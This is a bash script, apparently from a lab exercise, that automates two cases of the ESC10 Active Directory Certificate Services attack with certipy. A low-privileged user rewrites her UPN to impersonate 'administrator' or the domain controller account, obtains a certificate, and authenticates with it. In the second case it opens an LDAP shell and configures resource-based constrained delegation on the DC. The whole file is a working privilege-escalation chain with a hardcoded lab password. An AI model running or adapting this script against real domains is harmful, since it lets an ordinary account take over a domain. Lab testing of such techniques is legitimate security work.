#!/usr/bin/env bash
# esc10-run.sh - Wave 3 block 5, ESC10 case 1 and case 2.
# Case 1: alice rewrites her own UPN to "administrator" and uses the User template.
# Case 2: CMM must be 0x4 on the DC (set by the caller); alice rewrites her UPN to
#         "DC01$@lab.local", enrols, binds over Schannel (-ldap-shell) and tries
#         set_rbcd on DC01$ itself (open question 22).
# Usage: esc10-run.sh [case1|case2|both]
set -u
export PATH=$HOME/.local/bin:$PATH
W=/home/labuser/h19/esc10; mkdir -p "$W"; cd "$W" || exit 1
DC=10.0.0.10; NS=10.0.0.10; TARGET=ca01.lab.local
ALICE=( -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $DC -ns $NS )
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }
MODE="${1:-both}"

case1() {
  say "CASE 1: alice UPN -> administrator, User template, PKINIT"
  certipy account "${ALICE[@]}" -user alice -upn administrator update 2>&1 | tail -3
  certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $DC -ns $NS -target $TARGET \
    -ca LAB-CA01-CA -template User -out esc10c1-administrator 2>&1 | tail -10
  certipy account "${ALICE[@]}" -user alice -upn 'alice@lab.local' update 2>&1 | tail -2
  KRB5CCNAME=$W/c1.ccache certipy auth -pfx esc10c1-administrator.pfx -dc-ip $DC -ns $NS -domain lab.local 2>&1 | tail -10
}

case2() {
  say "CASE 2: alice UPN -> DC01\$@lab.local, User template, Schannel bind"
  certipy account "${ALICE[@]}" -user alice -upn 'DC01$@lab.local' update 2>&1 | tail -3
  certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $DC -ns $NS -target $TARGET \
    -ca LAB-CA01-CA -template User -out esc10c2-dc01 2>&1 | tail -10
  certipy account "${ALICE[@]}" -user alice -upn 'alice@lab.local' update 2>&1 | tail -2
  say "CASE 2: LDAPS bind with the certificate (ldap-shell), then set_rbcd DC01\$"
  printf 'set_rbcd DC01$\n' | timeout 120 certipy auth -pfx esc10c2-dc01.pfx -dc-ip $DC -ns $NS -ldap-shell 2>&1 | tail -20
}

[ "$MODE" = "case1" ] || [ "$MODE" = "both" ] && case1
[ "$MODE" = "case2" ] || [ "$MODE" = "both" ] && case2
echo "RESULT: ESC10_RUN_DONE"
